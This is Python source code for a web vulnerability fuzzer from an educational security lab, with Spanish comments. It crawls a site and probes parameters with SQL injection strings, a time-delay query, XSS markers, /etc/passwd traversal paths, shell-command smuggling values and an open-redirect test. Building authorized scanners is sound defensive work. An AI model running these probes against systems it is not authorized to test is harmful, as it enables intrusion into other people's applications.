"""Fuzzer DAST generico: ataca cualquier target, no solo el lab.

Flujo de un escaner dinamico real:
  1. SPIDER  - crawl ligero del sitio: links internos + formularios
  2. PARAM MINING - extrae parametros de query-strings y forms
  3. INYECCION - prueba cada parametro con payloads de deteccion y
     confirma con tecnicas robustas (sin falsos positivos):
       - SQLi error-based  (firma de error SQL en la respuesta)
       - SQLi boolean      (TRUE vs FALSE producen respuestas distintas)
       - SQLi time-based   (payload con delay -> latencia anomala)
       - XSS reflejado     (payload marcado se refleja sin escapar)
       - Command injection (token unico eco / time-based)
       - Path traversal    (contenido tipo /etc/passwd)
       - SSTI              ({{7*7}} -> 49)
       - Open redirect     (Location a dominio externo)

Pensado para auditar paginas propias con autorizacion. Respeta un
limite de paginas y timeouts; no realiza acciones destructivas.
"""
from __future__ import annotations

import re
import time
from collections import deque
from dataclasses import dataclass, field
from datetime import datetime
from typing import Dict, List, Optional, Set, Tuple
from urllib.parse import parse_qs, urlencode, urljoin, urlparse, urlunparse
from urllib.robotparser import RobotFileParser

import requests

from attacks._reflect import reflect_executable as _reflect_executable
from lab import target_policy

try:
    from bs4 import BeautifulSoup
    _HAS_BS4 = True
except ImportError:
    _HAS_BS4 = False


_SQL_ERRORS = [
    "you have an error in your sql syntax", "warning: mysql",
    "unclosed quotation mark", "quoted string not properly terminated",
    "sqlite3.operationalerror", "sqlite3.", "near \"",
    "psycopg2.", "pg_query", "ora-0", "odbc", "sqlstate",
    "system.data.sqlclient", "microsoft odbc",
]
_MARK = "Fz9X7"   # marcador unico para XSS reflejado
_CMDTOK = "FUZZCMDTOK42"
# Senales de /etc/passwd o win.ini. Las "fuertes" son inequivocas y por
# si solas confirman; las "debiles" pueden aparecer en HTML normal y solo
# cuentan si hay 2+ Y no estaban ya en el baseline.
_PT_STRONG = ("root:x:0:0:", "daemon:x:1:1:", "nobody:x:")
_PT_WEAK = ("root:!", "[fonts]", "[extensions]", "[mci extensions]",
            "for 16-bit app support")
# SSTI canary: 8888*8888 = 78996544. 8 digitos, virtualmente nunca
# aparece por casualidad en HTML.
_SSTI_PROBE = "{{8888*8888}}"
_SSTI_EXPECT = "78996544"

# Param mining: nombres de parametros comunes de alto valor. Un escaner
# real prueba estos en CADA endpoint aunque no esten enlazados en el
# HTML (params ocultos / no documentados).
_PARAM_WORDLIST = [
    "q", "search", "query", "s", "id", "page", "p", "url", "uri",
    "file", "filename", "path", "dir", "doc", "download", "template",
    "view", "name", "next", "redirect", "return", "returnurl", "dest",
    "continue", "host", "ip", "cmd", "exec", "ping", "domain", "lang",
    "ref", "callback", "data", "input", "msg", "content",
]

# Endpoints comunes donde suele haber params explotables (se combinan
# con la wordlist aunque el spider no los encuentre enlazados).
_ENDPOINT_HINTS = [
    "/", "/search", "/fetch", "/preview", "/redirect", "/download/",
    "/download", "/api/users", "/tools/ping", "/page", "/view",
    "/file", "/proxy", "/render", "/include",
]


@dataclass
class Finding:
    url: str
    param: str
    vuln: str
    severity: str
    payload: str
    evidence: str
    technique: str

    def to_dict(self):
        from dataclasses import asdict
        return asdict(self)


@dataclass
class FuzzReport:
    target: str
    timestamp: str
    pages_crawled: int = 0
    params_tested: int = 0
    requests_sent: int = 0
    findings: List[Finding] = field(default_factory=list)
    crawled_urls: List[str] = field(default_factory=list)
    errors: List[str] = field(default_factory=list)
    requests_skipped: int = 0   # omitidos por robots.txt

    def to_dict(self):
        d = {"target": self.target, "timestamp": self.timestamp,
             "pages_crawled": self.pages_crawled,
             "params_tested": self.params_tested,
             "requests_sent": self.requests_sent,
             "requests_skipped": self.requests_skipped,
             "crawled_urls": self.crawled_urls,
             "errors": self.errors,
             "findings": [f.to_dict() for f in self.findings]}
        return d


class _Ctx:
    def __init__(self, sess, timeout, fast, delay=0.0, robots=None):
        self.sess = sess
        self.timeout = timeout
        self.fast = fast
        self.delay = max(0.0, delay)   # pausa cortes entre requests
        self.robots = robots           # RobotFileParser o None
        self.req = 0
        self.skipped = 0               # requests omitidos por robots.txt

    def _throttle(self):
        if self.delay:
            time.sleep(self.delay)

    def allowed(self, url) -> bool:
        if self.robots is None:
            return True
        try:
            return self.robots.can_fetch("*", url)
        except Exception:
            return True

    def get(self, url, **kw):
        if not self.allowed(url):
            self.skipped += 1
            return None
        kw.setdefault("timeout", self.timeout)
        kw.setdefault("allow_redirects", False)
        self.req += 1
        try:
            return self.sess.get(url, **kw)
        except requests.RequestException:
            return None
        finally:
            self._throttle()

    def post(self, url, **kw):
        if not self.allowed(url):
            self.skipped += 1
            return None
        kw.setdefault("timeout", self.timeout)
        kw.setdefault("allow_redirects", False)
        self.req += 1
        try:
            return self.sess.post(url, **kw)
        except requests.RequestException:
            return None
        finally:
            self._throttle()


def _load_robots(sess, base: str, timeout: float):
    """Descarga /robots.txt con la sesion del fuzzer y lo parsea.

    Se usa la sesion (no el fetch propio de RobotFileParser) para
    respetar timeout/User-Agent. Si falla, devuelve None (sin reglas).
    """
    pr = urlparse(base)
    robots_url = f"{pr.scheme}://{pr.netloc}/robots.txt"
    try:
        r = sess.get(robots_url, timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return None
    if r is None or r.status_code >= 400:
        return None
    rp = RobotFileParser()
    rp.set_url(robots_url)
    try:
        rp.parse(r.text.splitlines())
    except Exception:
        return None
    return rp


# ---------- SPIDER ----------
def _same_host(a: str, b: str) -> bool:
    return urlparse(a).netloc == urlparse(b).netloc


def _spider(ctx: _Ctx, base: str, max_pages: int) -> Tuple[
        List[str], List[dict]]:
    seen: Set[str] = set()
    q = deque([base])
    pages: List[str] = []
    forms: List[dict] = []
    while q and len(pages) < max_pages:
        url = q.popleft()
        if url in seen:
            continue
        seen.add(url)
        r = ctx.get(url)
        if r is None or r.status_code >= 400:
            continue
        ct = r.headers.get("Content-Type", "")
        if "html" not in ct.lower():
            continue
        pages.append(url)
        if not _HAS_BS4:
            # extraccion minima por regex
            for href in re.findall(r'href=["\']([^"\']+)', r.text):
                nu = urljoin(url, href)
                if _same_host(base, nu) and nu not in seen:
                    q.append(nu.split("#")[0])
            continue
        soup = BeautifulSoup(r.text, "html.parser")
        for a in soup.find_all("a", href=True):
            nu = urljoin(url, a["href"]).split("#")[0]
            if _same_host(base, nu) and nu not in seen:
                q.append(nu)
        for f in soup.find_all("form"):
            action = urljoin(url, f.get("action") or url)
            method = (f.get("method") or "get").lower()
            fields = []
            for inp in f.find_all(["input", "textarea", "select"]):
                nm = inp.get("name")
                if nm:
                    fields.append(nm)
            if fields:
                forms.append({"action": action, "method": method,
                              "fields": fields})
    return pages, forms


# ---------- PARAM MINING ----------
def _params_from_url(url: str) -> List[str]:
    qs = parse_qs(urlparse(url).query)
    return list(qs.keys())


def _set_param(url: str, param: str, value: str) -> str:
    pr = urlparse(url)
    qs = parse_qs(pr.query)
    qs[param] = [value]
    new_q = urlencode({k: v[0] for k, v in qs.items()})
    return urlunparse((pr.scheme, pr.netloc, pr.path, pr.params,
                       new_q, ""))


# ---------- INYECCIONES ----------
def _baseline(ctx, url):
    r = ctx.get(url)
    return (r.text if r is not None else ""), (
        r.status_code if r is not None else 0)


def _median(xs):
    s = sorted(xs)
    n = len(s)
    if n == 0:
        return 0.0
    mid = n // 2
    return s[mid] if n % 2 else (s[mid - 1] + s[mid]) / 2.0


def _test_param(ctx: _Ctx, url: str, param: str,
                base_text: str) -> Optional[Finding]:
    # ---- XSS reflejado ----
    # El tag <x{MARK}> solo sobrevive literal si el server NO escapo '<'.
    # Ademas exigimos que no este dentro de <textarea>/<script> (donde no
    # ejecuta) para no inflar el hallazgo.
    xss = f"<x{_MARK}>'\"`"
    u = _set_param(url, param, xss)
    r = ctx.get(u)
    if r is not None and f"<x{_MARK}>" in r.text and _reflect_executable(
            r.text, f"<x{_MARK}>"):
        return Finding(url, param, "XSS Reflejado", "MEDIUM", xss,
                       f"payload reflejado sin escapar (<x{_MARK}>)",
                       "reflected-marker")

    base_low = (base_text or "").lower()

    # ---- SSTI ----
    # Probe de 8 digitos: solo dispara si el resultado aritmetico aparece
    # y NO estaba ya en el baseline (descarta numeros que la pagina pinta
    # de por si) y el template no se devolvio literal.
    r = ctx.get(_set_param(url, param, _SSTI_PROBE))
    if (r is not None and _SSTI_EXPECT in r.text
            and _SSTI_EXPECT not in base_text
            and _SSTI_PROBE not in r.text):
        return Finding(url, param, "SSTI", "CRITICAL", _SSTI_PROBE,
                       f"expresion evaluada a {_SSTI_EXPECT}",
                       "template-eval")

    # ---- SQLi error-based ----
    # Solo cuenta una firma de error que NO estuviera ya en el baseline:
    # asi una pagina de docs que muestra "SQL syntax" como ejemplo no es
    # un falso positivo.
    r = ctx.get(_set_param(url, param, "'\"`)"))
    if r is not None:
        low = r.text.lower()
        for sig in _SQL_ERRORS:
            if sig in low and sig not in base_low:
                return Finding(url, param, "SQL Injection", "CRITICAL",
                               "'\"`)", f"error SQL: {sig}",
                               "error-based")

    # ---- SQLi boolean-based ----
    # Medimos la varianza natural de la pagina (dos baselines): muchas
    # paginas cambian de tamano entre requests (CSRF tokens, timestamps,
    # anuncios). Solo es senal si TRUE y FALSE divergen MUCHO mas que esa
    # varianza, y ademas una de las dos se parece al baseline.
    b2 = ctx.get(_set_param(url, param, "1"))
    natural = abs(len(b2.text) - len(base_text)) if b2 is not None else 0
    rt = ctx.get(_set_param(url, param, "1' OR '1'='1"))
    rf = ctx.get(_set_param(url, param, "1' AND '1'='2"))
    if rt is not None and rf is not None and rt.status_code == 200:
        lt, lf, lb = len(rt.text), len(rf.text), len(base_text)
        margin = max(120, natural * 4)
        true_like_base = abs(lt - lb) <= margin // 2
        false_diverges = abs(lf - lb) > margin
        if abs(lt - lf) > margin and (true_like_base or false_diverges):
            return Finding(url, param, "SQL Injection", "CRITICAL",
                           "OR '1'='1  vs  AND '1'='2",
                           f"TRUE({lt}B)/FALSE({lf}B) divergen "
                           f">{margin}B (ruido base ~{natural}B)",
                           "boolean-blind")

    # ---- Path traversal ----
    # Una firma fuerte (root:x:0:0:) confirma sola. Las debiles solo
    # cuentan si hay 2+ y no estaban ya en el baseline.
    for pl in ("../../../../etc/passwd",
               "..%2f..%2f..%2f..%2fetc%2fpasswd",
               "../../../../windows/win.ini",
               "../lab_etc/passwd"):
        r = ctx.get(_set_param(url, param, pl))
        if r is None:
            continue
        txt = r.text
        if any(s in txt for s in _PT_STRONG):
            return Finding(url, param, "Path Traversal", "HIGH", pl,
                           "contenido tipo /etc/passwd o win.ini",
                           "file-read")
        weak = [s for s in _PT_WEAK
                if s in txt and s not in base_text]
        if len(weak) >= 2:
            return Finding(url, param, "Path Traversal", "HIGH", pl,
                           f"multiples firmas de archivo de sistema: "
                           f"{weak}", "file-read")

    # ---- Open redirect ----
    r = ctx.get(_set_param(url, param, "https://evil.example.com"))
    if r is not None and r.status_code in (301, 302, 303, 307, 308):
        loc = r.headers.get("Location", "")
        if "evil.example.com" in loc:
            return Finding(url, param, "Open Redirect", "MEDIUM",
                           "https://evil.example.com",
                           f"Location: {loc}", "redirect")

    # ---- Command injection (eco token) ----
    for sep in (";", "|", "&&", "`"):
        pl = f"127.0.0.1 {sep} echo {_CMDTOK}"
        r = ctx.get(_set_param(url, param, pl))
        if r is not None and _CMDTOK in r.text.replace(pl, ""):
            return Finding(url, param, "Command Injection", "CRITICAL",
                           pl, f"token {_CMDTOK} ejecutado",
                           "echo-token")

    # ---- SQLi time-based (solo si no fast) ----
    # Varias muestras + mediana para no confundir un pico de red con una
    # inyeccion: exigimos que el PEOR caso inyectado siga muy por encima
    # del baseline mediano.
    if not ctx.fast:
        try:
            base_samples = []
            for _ in range(3):
                t0 = time.time()
                ctx.get(_set_param(url, param, "1"))
                base_samples.append(time.time() - t0)
            tb = _median(base_samples)
            delay = ("1' AND 1=(SELECT count(*) FROM (WITH RECURSIVE "
                     "r(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM r "
                     "WHERE i<9000000) SELECT i FROM r))-- -")
            inj_samples = []
            for _ in range(2):
                t0 = time.time()
                ctx.get(_set_param(url, param, delay))
                inj_samples.append(time.time() - t0)
            ti = min(inj_samples)   # el caso mas conservador
            if ti - tb > 2.0 and ti > tb * 2.5 + 1.0:
                return Finding(url, param, "SQL Injection", "CRITICAL",
                               "WITH RECURSIVE (delay)",
                               f"latencia base~{tb:.2f}s "
                               f"inyeccion(min)~{ti:.2f}s", "time-based")
        except Exception:
            pass
    return None


def run_fuzzer(base_url: str, timeout: float = 5.0,
               max_pages: int = 25, fast: bool = False,
               delay: float = 0.0, respect_robots: bool = False,
               progress_cb=None,
               authorized: bool = False) -> FuzzReport:
    base = target_policy.normalize(base_url).rstrip("/")
    # RNF-02: hosts externos solo con autorizacion explicita.
    target_policy.check(base, authorized=authorized, what="el fuzzer")
    rep = FuzzReport(target=base, timestamp=datetime.now().isoformat())
    sess = requests.Session()
    sess.headers["User-Agent"] = "CyberSec-CMS-Lab Fuzzer (Educational)"
    sess.max_redirects = 3

    def _say(m):
        if progress_cb:
            try:
                progress_cb(m)
            except Exception:
                pass

    robots = None
    if respect_robots:
        robots = _load_robots(sess, base, timeout)
        _say("robots.txt: reglas cargadas" if robots is not None
             else "robots.txt: sin reglas (no encontrado)")
    ctx = _Ctx(sess, timeout, fast, delay=delay, robots=robots)

    _say("spider: crawleando el sitio...")
    pages, forms = _spider(ctx, base, max_pages)
    rep.pages_crawled = len(pages)
    rep.crawled_urls = pages[:50]
    _say(f"spider: {len(pages)} paginas, {len(forms)} formularios")

    # endpoints con parametros GET ya presentes en la URL
    targets: List[Tuple[str, str]] = []  # (url, param)
    for u in pages:
        for pn in _params_from_url(u):
            targets.append((u, pn))
    # forms GET -> sinteticos
    for fm in forms:
        if fm["method"] == "get":
            for fld in fm["fields"]:
                targets.append((_set_param(fm["action"], fld, "1"), fld))

    # ---- PARAM MINING: probar params ocultos en cada endpoint ----
    # base de endpoints = paths crawleados (sin query) + hints comunes
    endpoints: Set[str] = set()
    for u in pages:
        pr = urlparse(u)
        endpoints.add(f"{pr.scheme}://{pr.netloc}{pr.path}")
    for hint in _ENDPOINT_HINTS:
        endpoints.add(base + hint)
    # filtrar a endpoints vivos (status < 400) para no fuzzear 404s
    live_eps = []
    for ep in sorted(endpoints):
        r = ctx.get(ep)
        if r is not None and r.status_code < 500:
            live_eps.append(ep)
    _say(f"param mining: {len(live_eps)} endpoints vivos x "
         f"{len(_PARAM_WORDLIST)} params")
    for ep in live_eps:
        for pn in _PARAM_WORDLIST:
            targets.append((_set_param(ep, pn, "1"), pn))

    # dedup
    uniq = list({(u, p) for u, p in targets})
    _say(f"param mining: {len(uniq)} (endpoint,param) a fuzzear")

    # Canario multi-detector: si la respuesta NO cambia vs baseline ni
    # refleja el marcador, el param es ignorado -> se descarta sin
    # gastar la bateria completa (de ~12 a ~1-2 requests por combo).
    _CANARY = f"{_MARK}'\"{_SSTI_PROBE}"

    def _interesting(u, pn, base_text, natural):
        r = ctx.get(_set_param(u, pn, _CANARY))
        if r is None:
            return False
        t = r.text or ""
        base_low = (base_text or "").lower()
        # marcador reflejado -> el param entra al output
        if _MARK in t:
            return True
        # SSTI evaluado y no presente en baseline
        if _SSTI_EXPECT in t and _SSTI_EXPECT not in base_text:
            return True
        low = t.lower()
        # error SQL NUEVO (no estaba en baseline) -> el param toca la query
        if any(s in low and s not in base_low for s in _SQL_ERRORS):
            return True
        # cambio de tamano que supere el ruido natural de la pagina
        margin = max(80, natural * 4)
        return abs(len(t) - len(base_text)) > margin

    seen_vuln = set()
    deep = 0
    # cache de baseline+ruido por endpoint (evita re-pedir por cada param)
    _ep_base: Dict[str, Tuple[str, int]] = {}
    for i, (u, pn) in enumerate(uniq):
        ep_key = u.split("?")[0]
        if ep_key not in _ep_base:
            b1, _ = _baseline(ctx, u)
            b2, _ = _baseline(ctx, u)
            _ep_base[ep_key] = (b1, abs(len(b1) - len(b2)))
        base_text, natural = _ep_base[ep_key]
        rep.params_tested += 1
        if not _interesting(u, pn, base_text, natural):
            continue
        deep += 1
        _say(f"deep-fuzz [{deep}] {urlparse(u).path}?{pn}=")
        try:
            f = _test_param(ctx, u, pn, base_text)
        except Exception as e:
            rep.errors.append(f"{u} {pn}: {e}")
            f = None
        if f:
            key = (urlparse(f.url).path, f.param, f.vuln)
            if key not in seen_vuln:
                seen_vuln.add(key)
                rep.findings.append(f)
                _say(f"  >> {f.vuln} en '{f.param}' ({f.technique})")

    # forms POST: probar inyeccion en el primer campo (PoC)
    for fm in forms:
        if fm["method"] != "post" or not fm["fields"]:
            continue
        fld = fm["fields"][0]
        data = {x: "1" for x in fm["fields"]}
        data[fld] = f"<x{_MARK}>"
        r = ctx.post(fm["action"], data=data)
        rep.params_tested += 1
        if (r is not None and f"<x{_MARK}>" in r.text
                and _reflect_executable(r.text, f"<x{_MARK}>")):
            key = (urlparse(fm["action"]).path, fld, "XSS Almacenado")
            if key not in seen_vuln:
                seen_vuln.add(key)
                rep.findings.append(Finding(
                    fm["action"], fld, "XSS (form POST)", "HIGH",
                    f"<x{_MARK}>", "payload reflejado tras POST",
                    "form-reflected"))

    rep.requests_sent = ctx.req
    rep.requests_skipped = ctx.skipped
    extra = (f", {ctx.skipped} omitidos por robots.txt"
             if ctx.skipped else "")
    _say(f"fuzzing completo: {len(rep.findings)} hallazgos, "
         f"{ctx.req} requests{extra}")
    return rep


if __name__ == "__main__":
    import json
    import sys
    tgt = target_policy.cli_target(sys.argv, what="el fuzzer")
    rep = run_fuzzer(tgt, progress_cb=lambda m: print(f"[fuzz] {m}"),
                     authorized="--authorized" in sys.argv[1:])
    d = rep.to_dict()
    print(json.dumps({
        "pages": d["pages_crawled"], "params": d["params_tested"],
        "requests": d["requests_sent"],
        "findings": [f"{f['vuln']} @ {f['param']} ({f['technique']})"
                     for f in d["findings"]],
    }, indent=2, ensure_ascii=False))
